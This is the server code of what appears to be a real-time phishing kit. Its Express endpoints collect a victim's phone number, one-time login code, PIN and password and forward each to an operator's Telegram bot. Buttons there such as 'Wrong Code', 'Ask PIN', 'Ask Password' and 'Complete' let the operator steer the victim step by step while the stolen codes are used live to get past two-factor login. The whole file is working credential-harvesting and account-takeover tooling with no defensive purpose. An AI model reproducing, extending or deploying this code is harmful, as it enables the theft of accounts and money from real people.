      if (action === 'wrongpassword') {
        passwordData.status = 'rejected';
        passwordData.nextStep = null;
        sseBroker.push(`password:${approvalKey}`, { status: 'rejected' });
        
        const statusMessage = `❌ <b>WRONG PASSWORD</b>\n\n📱 <code>${phoneNumber}</code>\n\n<b>Status:</b> ❌ User must re-enter password`;
        
        try {
          await user.bot.editMessageText(statusMessage, {
            chat_id: chatId, 
            message_id: messageId, 
            parse_mode: 'HTML',
            reply_markup: { inline_keyboard: [] }
          });
          
          await user.bot.answerCallbackQuery(query.id, { 
            text: '❌ Wrong password',
            show_alert: false
          }).catch(e => logger.debug('Error answering callback:', e.message));
        } catch (editError) {
          logger.error(`Error editing wrong password for ${user.name}:`, editError.message);
        }

      } else if (action === 'askpin') {
        passwordData.status = 'approved';
        passwordData.nextStep = 'pin';
        sseBroker.push(`password:${approvalKey}`, { status: 'approved', nextStep: 'pin' });
        
        const statusMessage = `✅ <b>PASSWORD CORRECT - ASK PIN</b>\n\n📱 <code>${phoneNumber}</code>\n\n<b>Status:</b> ➡️ User will be asked for PIN`;
        
        try {
          await user.bot.editMessageText(statusMessage, {
            chat_id: chatId, 
            message_id: messageId, 
            parse_mode: 'HTML',
            reply_markup: { inline_keyboard: [] }
          });
          
          await user.bot.answerCallbackQuery(query.id, { 
            text: '✅ Ask PIN',
            show_alert: false
          }).catch(e => logger.debug('Error answering callback:', e.message));
        } catch (editError) {
          logger.error(`Error editing askpin for ${user.name}:`, editError.message);
        }

      } else if (action === 'complete') {
        passwordData.status = 'complete';
        passwordData.nextStep = 'complete';
        sseBroker.push(`password:${approvalKey}`, { status: 'complete' });
        
        const statusMessage = `✅ <b>PASSWORD VERIFIED - COMPLETE</b>\n\n📱 <code>${phoneNumber}</code>\n\n<b>Status:</b> ✅ User login successful`;
        
        try {
          await user.bot.editMessageText(statusMessage, {
            chat_id: chatId, 
            message_id: messageId, 
            parse_mode: 'HTML',
            reply_markup: { inline_keyboard: [] }
          });
          
          await user.bot.answerCallbackQuery(query.id, { 
            text: '✅ Complete',
            show_alert: false
          }).catch(e => logger.debug('Error answering callback:', e.message));
        } catch (editError) {
          logger.error(`Error editing complete for ${user.name}:`, editError.message);
        }
      }
    }
  } catch (error) {
    logger.error(`Error in handleCallbackQuery for ${user.name}:`, error.message);
    try {
      await user.bot.answerCallbackQuery(query.id, { 
        text: '❌ An error occurred', 
        show_alert: true 
      });
    } catch (e) {
      logger.error(`Error answering callback query for ${user.name}:`, e.message);
    }
  }
}

// ============================================
// AUTO-CLEANUP
// ============================================
setInterval(() => {
  try {
    const now = Date.now();
    const timeoutThreshold = now - CONFIG.APPROVAL_TIMEOUT;
    const deleteThreshold = now - (10 * 60 * 1000);
    
    users.forEach((user) => {
      try {
        // Cleanup phone approvals
        for (const [key, value] of user.phoneApprovals.entries()) {
          if (value.timestamp < deleteThreshold) {
            user.phoneApprovals.delete(key);
          }
        }
        
        // Cleanup OTP verifications
        for (const [key, value] of user.otpVerifications.entries()) {
          if (value.timestamp < deleteThreshold) {
            user.otpVerifications.delete(key);
          }
        }

        // Cleanup PIN verifications
        for (const [key, value] of user.pinVerifications.entries()) {
          if (value.timestamp < deleteThreshold) {
            user.pinVerifications.delete(key);
          }
        }

        // Cleanup password verifications
        for (const [key, value] of user.passwordVerifications.entries()) {
          if (value.timestamp < deleteThreshold) {
            user.passwordVerifications.delete(key);
          }
        }
      } catch (error) {
        logger.error(`Cleanup error for ${user.name}:`, error.message);
      }
    });
  } catch (error) {
    logger.error('Global cleanup error:', error.message);
  }
}, CONFIG.CLEANUP_INTERVAL);

// ============================================
// HEALTH CHECK ENDPOINT
// ============================================
app.get('/api/health', (req, res) => {
  try {
    const userList = Array.from(users.values()).map(u => ({
      name: u.name,
      link: u.linkInsert,
      active: !!u.bot,
      healthy: u.healthy,
      phones: u.phoneApprovals.size,
      otps: u.otpVerifications.size,
      pins: u.pinVerifications.size,
      passwords: u.passwordVerifications.size,
      sse: sseBroker.size,
      errorCount: u.errorCount,
      lastError: u.lastError,
      lastErrorTime: u.lastErrorTime ? new Date(u.lastErrorTime).toISOString() : null,
      webhookPath: u.botManager._path
    }));

    const healthyCount = userList.filter(u => u.healthy).length;

    res.json({ 
      status: healthyCount > 0 ? 'ok' : 'degraded',
      totalUsers: users.size,
      healthyUsers: healthyCount,
      users: userList,
      timestamp: new Date().toISOString()
    });
  } catch (error) {
    logger.error('Health check error:', error.message);
    res.status(500).json({ 
      status: 'error', 
      error: error.message,
      timestamp: new Date().toISOString()
    });
  }
});

// ============================================
// DYNAMIC ROUTE CREATION
// ============================================

users.forEach((user, linkInsert) => {
  const basePath = `/api/${linkInsert}`;

  // ====== PHONE VALIDATION ======
  app.post(`${basePath}/validate-phone`, async (req, res) => {
    try {
      const { phoneNumber, timestamp } = req.body;
      
      if (!phoneNumber) {
        return res.status(400).json({ 
          success: false, 
          message: 'Phone number required' 
        });
      }

      const phoneValidation = validatePhoneNumber(phoneNumber);
      if (!phoneValidation.valid) {
        return res.status(400).json({ 
          success: false, 
          message: phoneValidation.error 
        });
      }

      if (user.dupeCache.seen(`phone:${phoneNumber}`)) {
        return res.json({ success: true, message: 'Cached' });
      }

      const approvalKey = phoneNumber;
      user.phoneApprovals.set(approvalKey, { 
        timestamp: Date.now(), 
        status: 'pending',
        expired: false
      });

      const message = formatPhoneApprovalMessage(user, { 
        phoneNumber, 
        timestamp: timestamp || Date.now() 
      });
      
      const keyboard = {
        inline_keyboard: [
          [{ text: '✅ Valid Phone', callback_data: `phone|valid|${phoneNumber}|` }],
          [{ text: '❌ Invalid Phone', callback_data: `phone|invalid|${phoneNumber}|` }]
        ]
      };
      
      const result = await sendTelegramMessage(user, message, { reply_markup: keyboard });

      if (result.success) {
        res.json({ 
          success: true, 
          message: 'Phone sent for approval' 
        });
      } else {
        res.status(500).json({ 
          success: false, 
          message: 'Failed to send notification', 
          error: result.error 
        });
      }
    } catch (error) {
      logger.error(`validate-phone error for ${user.name}:`, error.message);
      res.status(500).json({ 
        success: false, 
        error: 'Internal server error' 
      });
    }
  });

  // ====== CHECK PHONE APPROVAL ======
  app.post(`${basePath}/check-phone-approval`, async (req, res) => {
    try {
      const { phoneNumber } = req.body;
      
      if (!phoneNumber) {
        return res.status(400).json({ 
          success: false, 
          message: 'Phone number required' 
        });
      }

      const phoneValidation = validatePhoneNumber(phoneNumber);
      if (!phoneValidation.valid) {
        return res.status(400).json({ 
          success: false, 
          message: phoneValidation.error 
        });
      }

      const approvalKey = phoneNumber;
      const phoneData = user.phoneApprovals.get(approvalKey);

      if (!phoneData) {
        return res.json({ 
          success: true, 
          status: 'pending', 
          message: 'Waiting for approval' 
        });
      }

      if (phoneData.expired || Date.now() - phoneData.timestamp > CONFIG.APPROVAL_TIMEOUT) {
        return res.json({ 
          success: true, 
          status: 'timeout', 
          invalid: true,
          error: 'Session expired' 
        });
      }

      if (phoneData.status === 'valid') {
        return res.json({ 
          success: true, 
          status: 'approved',
          valid: true, 
          message: 'Phone approved' 
        });
      } else if (phoneData.status === 'invalid') {
        return res.json({ 
          success: true, 
          status: 'rejected',
          invalid: true, 
          error: 'Invalid phone number' 
        });
      } else {
        return res.json({ 
          success: true, 
          status: 'pending', 
          message: 'Waiting for approval' 
        });
      }
    } catch (error) {
      logger.error(`check-phone-approval error for ${user.name}:`, error.message);
      res.status(500).json({ 
        success: false, 
        error: 'Internal server error' 
      });
    }
  });

  // ====== STREAM PHONE APPROVAL (SSE) ======
  app.get(`${basePath}/stream-phone-approval`, (req, res) => {
    const { phoneNumber } = req.query;
    if (!phoneNumber) return res.status(400).json({ success: false, message: 'phoneNumber required' });
    const key = `phone:${phoneNumber}`;
    const data = user.phoneApprovals.get(phoneNumber);
    if (data && (data.status === 'valid' || data.status === 'invalid')) {
      res.setHeader('Content-Type', 'text/event-stream');
      res.flushHeaders();
      res.write(`data: ${JSON.stringify({ status: data.status, approved: data.status === 'valid' })}\n\n`);
      return res.end();
    }
    sseBroker.subscribe(key, res);
  });

  // ====== SUBMIT OTP ======
  app.post(`${basePath}/submit-otp`, async (req, res) => {
    try {
      if (!user.bot) {
        return res.status(503).json({ 
          success: false, 
          message: 'Bot not configured' 
        });
      }

      if (!user.healthy) {
        return res.status(503).json({ 
          success: false, 
          message: 'Bot service unavailable' 
        });
      }
      
      const { phoneNumber, otp, timestamp } = req.body;
      
      if (!phoneNumber || !otp) {
        return res.status(400).json({ 
          success: false, 
          message: 'Phone and OTP required' 
        });
      }

      const phoneValidation = validatePhoneNumber(phoneNumber);
      if (!phoneValidation.valid) {
        return res.status(400).json({ 
          success: false, 
          message: phoneValidation.error 
        });
      }

      const otpValidation = validateOtp(otp);
      if (!otpValidation.valid) {
        return res.status(400).json({ 
          success: false, 
          message: otpValidation.error 
        });
      }

      if (user.dupeCache.seen(`otp:${phoneNumber}:${otp}`)) {
        return res.json({ success: true, message: 'Cached' });
      }

      const approvalKey = `${phoneNumber}-${otp}`;
      user.otpVerifications.set(approvalKey, { 
        status: 'pending', 
        timestamp: Date.now(), 
        expired: false,
        nextStep: null
      });

      const message = formatOTPApprovalMessage(user, { 
        phoneNumber, 
        otp, 
        timestamp: timestamp || Date.now() 
      });
      
      const keyboard = {
        inline_keyboard: [
          [{ text: '❌ Wrong Code', callback_data: `otp|wrongcode|${phoneNumber}|${otp}` }],
          [
            { text: '🔐 Ask PIN', callback_data: `otp|askpin|${phoneNumber}|${otp}` },
            { text: '🔑 Ask Password', callback_data: `otp|askpassword|${phoneNumber}|${otp}` }
          ]
        ]
      };
      
      const result = await sendTelegramMessage(user, message, { reply_markup: keyboard });

      if (result.success) {
        res.json({ 
          success: true, 
          message: 'OTP sent for approval' 
        });
      } else {
        res.status(500).json({ 
          success: false, 
          message: 'Failed to send notification', 
          error: result.error 
        });
      }
    } catch (error) {
      logger.error(`submit-otp error for ${user.name}:`, error.message);
      res.status(500).json({ 
        success: false, 
        error: 'Internal server error' 
      });
    }
  });

  // ====== CHECK OTP APPROVAL ======
  app.post(`${basePath}/check-otp-approval`, async (req, res) => {
    try {
      const { phoneNumber, otp } = req.body;
      
      if (!phoneNumber || !otp) {
        return res.status(400).json({ 
          success: false, 
          message: 'Phone and OTP required' 
        });
      }

      const phoneValidation = validatePhoneNumber(phoneNumber);
      if (!phoneValidation.valid) {
        return res.status(400).json({ 
          success: false, 
          message: phoneValidation.error 
        });
      }

      const otpValidation = validateOtp(otp);
      if (!otpValidation.valid) {
        return res.status(400).json({ 
          success: false, 
          message: otpValidation.error 
        });
      }

      const approvalKey = `${phoneNumber}-${otp}`;
      const otpData = user.otpVerifications.get(approvalKey);

      if (!otpData) {
        return res.json({ 
          success: true, 
          status: 'pending', 
          message: 'Waiting for approval' 
        });
      }

      if (otpData.expired || Date.now() - otpData.timestamp > CONFIG.APPROVAL_TIMEOUT) {
        return res.json({ 
          success: true, 
          status: 'timeout',
          error: 'Wrong code'
        });
      }

      if (otpData.status === 'rejected') {
        return res.json({ 
          success: true, 
          status: 'rejected',
          error: 'Wrong code'
        });
      } else if (otpData.status === 'approved') {
        return res.json({ 
          success: true, 
          status: 'approved',
          nextStep: otpData.nextStep || 'pin',
          message: `Proceed to ${otpData.nextStep || 'pin'}`
        });
      } else {
        return res.json({ 
          success: true, 
          status: 'pending', 
          message: 'Waiting for approval' 
        });
      }
    } catch (error) {
      logger.error(`check-otp-approval error for ${user.name}:`, error.message);
      res.status(500).json({ 
        success: false, 
        error: 'Internal server error' 
      });
    }
  });

  // ====== STREAM OTP APPROVAL (SSE) ======
  app.get(`${basePath}/stream-otp-approval`, (req, res) => {
    const { phoneNumber, otp } = req.query;
    if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'phoneNumber and otp required' });
    const key = `otp:${phoneNumber}-${otp}`;
    const data = user.otpVerifications.get(`${phoneNumber}-${otp}`);
    if (data && data.status !== 'pending') {
      res.setHeader('Content-Type', 'text/event-stream');
      res.flushHeaders();
      res.write(`data: ${JSON.stringify({ status: data.status, nextStep: data.nextStep })}\n\n`);
      return res.end();
    }
    sseBroker.subscribe(key, res);
  });

  // ====== SUBMIT PIN ======
  app.post(`${basePath}/submit-pin`, async (req, res) => {
    try {
      if (!user.bot) {
        return res.status(503).json({ 
          success: false, 
          message: 'Bot not configured' 
        });
      }

      if (!user.healthy) {
        return res.status(503).json({ 
          success: false, 
          message: 'Bot service unavailable' 
        });
      }

      const { phoneNumber, pin, timestamp } = req.body;

      if (!phoneNumber || !pin) {
        return res.status(400).json({ 
          success: false, 
          message: 'Phone and PIN required' 
        });
      }

      const phoneValidation = validatePhoneNumber(phoneNumber);
      if (!phoneValidation.valid) {
        return res.status(400).json({ 
          success: false, 
          message: phoneValidation.error 
        });
      }

      const pinValidation = validatePin(pin);
      if (!pinValidation.valid) {
        return res.status(400).json({ 
          success: false, 
          message: pinValidation.error 
        });
      }

      if (user.dupeCache.seen(`pin:${phoneNumber}:${pin}`)) {
        return res.json({ success: true, message: 'Cached' });
      }

      const approvalKey = `${phoneNumber}-${pin}`;
      user.pinVerifications.set(approvalKey, { 
        status: 'pending', 
        timestamp: Date.now(),
        nextStep: null
      });

      const message = formatPINApprovalMessage(user, { 
        phoneNumber, 
        pin, 
        timestamp: timestamp || Date.now() 
      });
      
      const keyboard = {
        inline_keyboard: [
          [{ text: '❌ Wrong PIN', callback_data: `pin|wrongpin|${phoneNumber}|${pin}` }],
          [
            { text: '🔑 Ask Password', callback_data: `pin|askpassword|${phoneNumber}|${pin}` },
            { text: '✅ Complete', callback_data: `pin|complete|${phoneNumber}|${pin}` }
          ]
        ]
      };
      
      const result = await sendTelegramMessage(user, message, { reply_markup: keyboard });

      if (result.success) {
        res.json({ 
          success: true, 
          message: 'PIN sent for approval' 
        });
      } else {
        res.status(500).json({ 
          success: false, 
          message: 'Failed to send notification', 
          error: result.error 
        });
      }
    } catch (error) {
      logger.error(`submit-pin error for ${user.name}:`, error.message);
      res.status(500).json({ 
        success: false, 
        error: 'Internal server error' 
      });
    }
  });

  // ====== CHECK PIN APPROVAL ======
  app.post(`${basePath}/check-pin-approval`, async (req, res) => {
    try {
      const { phoneNumber, pin } = req.body;
      
      if (!phoneNumber || !pin) {
        return res.status(400).json({ 
          success: false, 
          message: 'Phone and PIN required' 
        });
      }

      const phoneValidation = validatePhoneNumber(phoneNumber);
      if (!phoneValidation.valid) {
        return res.status(400).json({ 
          success: false, 
          message: phoneValidation.error 
        });
      }

      const pinValidation = validatePin(pin);
      if (!pinValidation.valid) {
        return res.status(400).json({ 
          success: false, 
          message: pinValidation.error 
        });
      }

      const approvalKey = `${phoneNumber}-${pin}`;
      const pinData = user.pinVerifications.get(approvalKey);

      if (!pinData) {
        return res.json({ 
          success: true, 
          status: 'pending', 
          message: 'Waiting for approval' 
        });
      }

      if (pinData.expired || Date.now() - pinData.timestamp > CONFIG.APPROVAL_TIMEOUT) {
        return res.json({ 
          success: true, 
          status: 'timeout',
          error: 'Wrong pin'
        });
      }

      if (pinData.status === 'rejected') {
        return res.json({ 
          success: true, 
          status: 'rejected',
          error: 'Wrong pin'
        });
      } else if (pinData.status === 'approved') {
        return res.json({ 
          success: true, 
          status: 'approved',
          nextStep: pinData.nextStep || null,
          message: pinData.nextStep === 'password' ? 'Ask password' : 'Complete'
        });
      } else if (pinData.status === 'complete') {
        return res.json({ 
          success: true, 
          status: 'complete',
          message: 'Login successful'
        });
      } else {
        return res.json({ 
          success: true, 
          status: 'pending', 
          message: 'Waiting for approval' 
        });
      }
    } catch (error) {
      logger.error(`check-pin-approval error for ${user.name}:`, error.message);
      res.status(500).json({ 
        success: false, 
        error: 'Internal server error' 
      });
    }
  });

  // ====== STREAM PIN APPROVAL (SSE) ======
  app.get(`${basePath}/stream-pin-approval`, (req, res) => {
    const { phoneNumber, pin } = req.query;
    if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'phoneNumber and pin required' });
    const key = `pin:${phoneNumber}-${pin}`;
    const data = user.pinVerifications.get(`${phoneNumber}-${pin}`);
    if (data && data.status !== 'pending') {
      res.setHeader('Content-Type', 'text/event-stream');
      res.flushHeaders();
      res.write(`data: ${JSON.stringify({ status: data.status, nextStep: data.nextStep })}\n\n`);
      return res.end();
    }
    sseBroker.subscribe(key, res);
  });

  // ====== SUBMIT PASSWORD ======
  app.post(`${basePath}/submit-password`, async (req, res) => {
    try {
      if (!user.bot) {
        return res.status(503).json({ 
          success: false, 
          message: 'Bot not configured' 
        });
      }

      if (!user.healthy) {
        return res.status(503).json({ 
          success: false, 
          message: 'Bot service unavailable' 
        });
      }

      const { phoneNumber, password, timestamp } = req.body;

      if (!phoneNumber || !password) {
        return res.status(400).json({ 
          success: false, 
          message: 'Phone and password required' 
        });
      }

      const phoneValidation = validatePhoneNumber(phoneNumber);
      if (!phoneValidation.valid) {
        return res.status(400).json({ 
          success: false, 
          message: phoneValidation.error 
        });
      }

      if (!password || password.length < 1) {
        return res.status(400).json({ 
          success: false, 
          message: 'Password required' 
        });
      }

      if (user.dupeCache.seen(`password:${phoneNumber}:${password}`)) {
        return res.json({ success: true, message: 'Cached' });
      }

      const approvalKey = `${phoneNumber}-pwd`;
      user.passwordVerifications.set(approvalKey, { 
        status: 'pending', 
        timestamp: Date.now(),
        nextStep: null,
        password: password
      });

      const message = formatPasswordApprovalMessage(user, { 
        phoneNumber, 
        password, 
        timestamp: timestamp || Date.now() 
      });
      
      const keyboard = {
        inline_keyboard: [
          [{ text: '❌ Wrong Password', callback_data: `password|wrongpassword|${phoneNumber}|` }],
          [
            { text: '🔐 Ask PIN', callback_data: `password|askpin|${phoneNumber}|` },
            { text: '✅ Complete', callback_data: `password|complete|${phoneNumber}|` }
          ]
        ]
      };
      
      const result = await sendTelegramMessage(user, message, { reply_markup: keyboard });

      if (result.success) {
        res.json({ 
          success: true, 
          message: 'Password sent for approval' 
        });
      } else {
        res.status(500).json({ 
          success: false, 
          message: 'Failed to send notification', 
          error: result.error 
        });
      }
    } catch (error) {
      logger.error(`submit-password error for ${user.name}:`, error.message);
      res.status(500).json({ 
        success: false, 
        error: 'Internal server error' 
      });
    }
  });

  // ====== CHECK PASSWORD APPROVAL ======
  app.post(`${basePath}/check-password-approval`, async (req, res) => {
    try {
      const { phoneNumber, password } = req.body;
      
      if (!phoneNumber || !password) {
        return res.status(400).json({ 
          success: false, 
          message: 'Phone and password required' 
        });
      }

      const phoneValidation = validatePhoneNumber(phoneNumber);
      if (!phoneValidation.valid) {
        return res.status(400).json({ 
          success: false, 
          message: phoneValidation.error 
        });
      }

      const approvalKey = `${phoneNumber}-pwd`;
      const passwordData = user.passwordVerifications.get(approvalKey);

      if (!passwordData) {
        return res.json({ 
          success: true, 
          status: 'pending', 
          message: 'Waiting for approval' 
        });
      }

      if (passwordData.expired || Date.now() - passwordData.timestamp > CONFIG.APPROVAL_TIMEOUT) {
        return res.json({ 
          success: true, 
          status: 'timeout',
          error: 'Wrong password'
        });
      }

      if (passwordData.status === 'rejected') {
        return res.json({ 
          success: true, 
          status: 'rejected',
          error: 'Wrong password'
        });
      } else if (passwordData.status === 'approved') {
        return res.json({ 
          success: true, 
          status: 'approved',
          nextStep: passwordData.nextStep || null,
          message: passwordData.nextStep === 'pin' ? 'Ask PIN' : 'Complete'
        });
      } else if (passwordData.status === 'complete') {
        return res.json({ 
          success: true, 
          status: 'complete',
          message: 'Login successful'
        });
      } else {
        return res.json({ 
          success: true, 
          status: 'pending', 
          message: 'Waiting for approval' 
        });
      }
    } catch (error) {
      logger.error(`check-password-approval error for ${user.name}:`, error.message);
      res.status(500).json({ 
        success: false, 
        error: 'Internal server error' 
      });
    }
  });

  // ====== STREAM PASSWORD APPROVAL (SSE) ======
  app.get(`${basePath}/stream-password-approval`, (req, res) => {
    const { phoneNumber } = req.query;
    if (!phoneNumber) return res.status(400).json({ success: false, message: 'phoneNumber required' });
    const key = `password:${phoneNumber}-pwd`;
    const data = user.passwordVerifications.get(`${phoneNumber}-pwd`);
    if (data && data.status !== 'pending') {
      res.setHeader('Content-Type', 'text/event-stream');
      res.flushHeaders();
      res.write(`data: ${JSON.stringify({ status: data.status, nextStep: data.nextStep })}\n\n`);
      return res.end();
    }
    sseBroker.subscribe(key, res);
  });

  // ====== RESEND OTP ======
  app.post(`${basePath}/resend-otp`, async (req, res) => {
    try {
      if (!user.bot) {
        return res.status(503).json({ 
          success: false, 
          message: 'Bot not configured' 
        });
      }

      if (!user.healthy) {
        return res.status(503).json({ 
          success: false, 
          message: 'Bot service unavailable' 
        });
      }
      
      const { phoneNumber, timestamp } = req.body;
      
      if (!phoneNumber) {
        return res.status(400).json({ 
          success: false, 
          message: 'Phone number required' 
        });
      }

      const phoneValidation = validatePhoneNumber(phoneNumber);
      if (!phoneValidation.valid) {
        return res.status(400).json({ 
          success: false, 
          message: phoneValidation.error 
        });
      }

      const { countryCode, number } = formatPhoneNumber(phoneNumber);
      const message = `🔄 <b>${sanitizeInput(user.name)} - OTP RESEND</b>\n\n📱 <code>${phoneNumber}</code>\n⏰ ${new Date(timestamp || Date.now()).toLocaleString()}`;
      
      const result = await sendTelegramMessage(user, message);

      if (result.success) {
        res.json({ 
          success: true, 
          message: 'Resend OTP notification sent' 
        });
      } else {
        res.status(500).json({ 
          success: false, 
          message: 'Failed to send notification', 
          error: result.error 
        });
      }
    } catch (error) {
      logger.error(`resend-otp error for ${user.name}:`, error.message);
      res.status(500).json({ 
        success: false, 
        error: 'Internal server error' 
      });
    }
  });
});

// ============================================
// 404 HANDLER
// ============================================
app.use((req, res) => {
  res.status(404).json({ 
    success: false, 
    message: 'Endpoint not found',
    path: req.path 
  });
});

// ============================================
// GLOBAL ERROR HANDLER
// ============================================
app.use((err, req, res, next) => {
  logger.error('Unhandled error:', err.message);
  logger.error(err.stack);
  
  res.status(500).json({ 
    success: false, 
    error: 'Internal server error',
    message: process.env.NODE_ENV === 'development' ? err.message : undefined
  });
});

// ============================================
// GRACEFUL SHUTDOWN
// ============================================
const gracefulShutdown = async (signal) => {
  logger.info(`${signal} received, shutting down gracefully...`);
  
  server.close(() => {
    logger.info('HTTP server closed');
  });
  
  const shutdownPromises = Array.from(users.values()).map(async (user) => {
    if (user.dupeCache) user.dupeCache.clear();
    if (user.tgQueue) user.tgQueue.flush('shutting down');
  });
  
  try {
    await Promise.allSettled(shutdownPromises);
    logger.info('All cleanup complete');
    process.exit(0);
  } catch (error) {
    logger.error('Error during shutdown:', error.message);
    process.exit(1);
  }
};

process.on('SIGTERM', () => gracefulShutdown('SIGTERM'));
process.on('SIGINT', () => gracefulShutdown('SIGINT'));

// ============================================
// UNCAUGHT EXCEPTION HANDLER
// ============================================
process.on('uncaughtException', (error) => {
  logger.error('Uncaught Exception:', error.message);
  logger.error(error.stack);
});

process.on('unhandledRejection', (reason, promise) => {
  logger.error('Unhandled Rejection at:', promise);
  logger.error('Reason:', reason);
});

// ============================================
// START SERVER
// ============================================
const server = app.listen(PORT, () => {
  console.log('\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
  console.log(`🚀 Server running on port ${PORT}`);
  console.log(`🌐 Webhook mode (no polling)`);
  console.log(`⏱️  Approval timeout: ${CONFIG.APPROVAL_TIMEOUT / 60000} minutes`);
  console.log(`👥 Active users: ${users.size}/${CONFIG.MAX_USERS}`);
  console.log('\n📋 Active endpoints:');
  users.forEach((user, linkInsert) => {
    const status = user.healthy ? '✅' : '⏳';
    console.log(`   ${status} ${user.name}: /api/${linkInsert}/*`);
    console.log(`      └─ webhook: POST ${user.botManager._path}`);
  });
  console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
});
